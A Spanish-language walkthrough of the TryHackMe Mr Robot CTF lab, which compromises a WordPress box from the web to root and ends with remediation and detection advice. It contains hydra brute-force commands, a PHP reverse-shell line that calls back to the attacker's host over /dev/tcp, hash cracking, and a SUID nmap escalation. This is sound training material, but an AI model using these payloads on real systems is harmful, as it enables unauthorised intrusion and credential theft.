---
title: "TryHackMe: Mr Robot CTF — tres claves, un WordPress y un SUID"
excerpt: "fsociety.dat. La caja homenaje a Mr. Robot cae por un robots.txt hablador, un login de WordPress sin límite de intentos, un hash débil y un nmap con SUID. Tres keys, de la web a root."
date: 2026-12-13
categories:
  - writeups
tags:
  - tryhackme
  - enumeracion
  - wordpress
  - wpscan
  - hydra
  - john
  - hashcat
  - reverse-shell
  - suid
  - gtfobins
  - escalada-privilegios
  - purple-team
toc: true
toc_sticky: true
lab:
  platform: TryHackMe
  room: Mr Robot CTF
  os: Linux (caja negra)
tools: [nmap, gobuster, wpscan, hydra, john, netcat, nmap-suid]
chain:
  - { l: "Reconocimiento", id: "T1046" }
  - { l: "robots.txt / fuzzing", id: "T1595.003" }
  - { l: "Fuerza bruta WordPress", id: "T1110.001" }
  - { l: "Reverse shell (theme editor)", id: "T1505.003" }
  - { l: "Crackeo de hash", id: "T1110.002" }
  - { l: "SUID a root", id: "T1548.001" }
attack:
  - { id: T1046, name: Network Service Discovery, tactic: Discovery }
  - { id: T1595.003, name: Wordlist Scanning, tactic: Reconnaissance }
  - { id: T1110.001, name: Password Guessing, tactic: Credential Access }
  - { id: T1110.002, name: Password Cracking, tactic: Credential Access }
  - { id: T1505.003, name: Web Shell, tactic: Persistence }
  - { id: T1059.004, name: Unix Shell, tactic: Execution }
  - { id: T1548.001, name: Setuid and Setgid, tactic: Privilege Escalation }
findings:
  - { id: F1, title: "robots.txt expone un diccionario y un fichero sensible", sev: baja, impact: "Pista directa de la ruta de ataque y wordlist a medida", fix: "No referenciar recursos sensibles en robots.txt", ref: "CWE-200" }
  - { id: F2, title: "Login de WordPress sin límite de intentos y con usuarios enumerables", sev: alta, impact: "Fuerza bruta de usuario y contraseña viable", fix: "Límite de intentos (plugin), 2FA, mensajes de error genéricos", ref: "CWE-307" }
  - { id: F3, title: "Editor de temas habilitado para el rol administrador", sev: alta, impact: "RCE escribiendo PHP en una plantilla del tema", fix: "DISALLOW_FILE_EDIT; mínimo privilegio en roles", ref: "CWE-94" }
  - { id: F4, title: "Hash de contraseña débil almacenado y legible", sev: alta, impact: "Crackeo offline y cambio de usuario", fix: "Hashes fuertes con sal; permisos estrictos sobre el fichero", ref: "CWE-916" }
  - { id: F5, title: "Binario nmap con bit SUID", sev: critica, impact: "Escalada directa a root (modo interactivo)", fix: "Quitar el SUID; auditar find -perm -4000", ref: "CWE-250" }
tldr_en: "The Mr. Robot homage box falls to a chatty robots.txt (a custom wordlist plus a sensitive file), a WordPress login with no rate-limiting and enumerable users, the theme editor enabled for admin (PHP RCE), a weak stored hash cracked offline, and an nmap binary left SUID for the final jump to root. Three keys, web to root, with hardening for each step."
---

> ⚠️ **Lab autorizado.** Todo esto se hizo en la sala **Mr Robot CTF** de TryHackMe, un entorno
> de práctica pensado para ser atacado. Las IPs son efímeras y van como placeholders (`<IP>`).
> **No publico las keys ni las contraseñas completas**: la idea es que resuelvas la sala tú.

## El objetivo

Caja homenaje a la serie. Hay **tres keys** escondidas y el reto es llegar a root. Como casi
siempre, la cadena la arma la configuración, no un 0-day: una web que habla de más, un WordPress
flojo y un binario con permisos indebidos.

## 1. Reconocimiento

```bash
nmap -sS -p- -T4 -oN nmap/all.txt <IP>
nmap -sVC -p 22,80,443 -oN nmap/serv.txt <IP>
```

Puertos **80/443** (Apache) — y el 22 filtrado. Todo apunta a la **web**.

## 2. robots.txt, el que habla de más

Lo primero en una web: `robots.txt`.

```
http://<IP>/robots.txt
```

Lista dos recursos muy golosos: un **diccionario** (`fsocity.dic`) y un fichero que resulta ser
la **key 1**. La primera key se saca leyendo directamente ese `.txt`. *(No la publico.)*

> **Por qué importa:** `robots.txt` no oculta nada, lo publicita. Nunca referencies ahí rutas
> sensibles.

El diccionario, además, tiene entradas repetidas. Lo limpio para que la fuerza bruta no tarde
una eternidad:

```bash
sort -u fsocity.dic > fsocity_clean.txt
```

## 3. WordPress: usuario y contraseña

Un `gobuster`/`wpscan` confirma **WordPress**. El login (`/wp-login.php`) distingue entre
"usuario inválido" y "contraseña incorrecta" → se puede **enumerar el usuario** primero y luego
la contraseña, usando el diccionario del paso anterior.

```bash
# usuario (mensaje "Invalid username")
hydra -L fsocity_clean.txt -p test <IP> http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:Invalid username" -t 4 -W 2

# contraseña del usuario hallado (mensaje "incorrect")
hydra -l <usuario> -P fsocity_clean.txt <IP> http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:is incorrect" -t 4 -W 2 -f
```

> **Nota de campo:** con `-t 64` el Apache de esta caja se satura y hydra muere con
> *"all children were disabled due too many connection errors"*. Bajar a **`-t 4`** y añadir
> `-W` lo resuelve. Y antes de teclear nada: `curl -I http://<IP>/wp-login.php` para confirmar
> que el servicio responde.

Caen usuario y contraseña del panel. *(Las dejo enmascaradas.)*

## 4. RCE por el editor de temas

Dentro de `wp-admin`, el rol administrador tiene habilitado el **editor de temas**. Edito una
plantilla PHP poco usada (p. ej. `404.php`) y le meto una reverse shell:

```php
<?php exec("bash -c 'bash -i >& /dev/tcp/<MI_IP>/<LPORT> 0>&1'"); ?>
```

Con el listener arriba (`nc -lvnp <LPORT>`), visito la plantilla y obtengo shell como el usuario
del servicio web (`daemon`). Estabilizo la TTY:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

## 5. De daemon a robot: crackeo offline

En el home del usuario `robot` hay dos ficheros: la **key 2** (que `daemon` **no** puede leer
todavía) y un **hash MD5** de su contraseña, que sí es legible. Lo crackeo offline:

```bash
# john o hashcat (-m 0 = MD5 raw)
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

Con la contraseña recuperada hago `su robot`.

> **Detalle que atasca a mucha gente:** `su` exige una **TTY real**. Desde la reverse shell de
> netcat falla aunque la clave sea correcta; por eso el `pty.spawn` del paso anterior es
> obligatorio **antes** del `su`. La contraseña, además, **no cambia** entre despliegues: es
> estática en la caja.

Ya como `robot`, leo la **key 2**. *(No la publico.)*

## 6. Escalada: nmap con SUID

Enumeración de SUID:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Aparece **`nmap`** con el bit activado — y esta versión trae el modo interactivo. Escalada de
manual ([GTFOBins](https://gtfobins.github.io/gtfobins/nmap/)):

```bash
nmap --interactive
nmap> !sh
# shell como root
```

Con root, leo la **key 3** en `/root`. *(Tampoco la publico.)*

## Cadena, en una línea

`robots.txt` (key 1 + diccionario) → login WordPress sin límite de intentos → editor de temas =
RCE como daemon → hash débil crackeado → `su robot` (key 2) → **nmap SUID** → root (key 3).

## Remediación

- **WordPress:** límite de intentos (plugin anti fuerza bruta), **2FA**, mensajes de error
  genéricos (no revelar "usuario inválido"), y `define('DISALLOW_FILE_EDIT', true);` para matar
  el editor de temas.
- **Credenciales:** hashes fuertes con sal (no MD5 raw) y permisos estrictos sobre cualquier
  fichero con secretos.
- **SUID:** quitar el bit de `nmap` (`chmod u-s`) y auditar `find / -perm -4000` de forma
  periódica.
- **Web:** no listar recursos sensibles en `robots.txt`.
- **Detección:** alertar por ráfagas de POST a `/wp-login.php`, cambios en ficheros del tema y
  ejecuciones interactivas de `nmap`/shells hijas de servicios web.
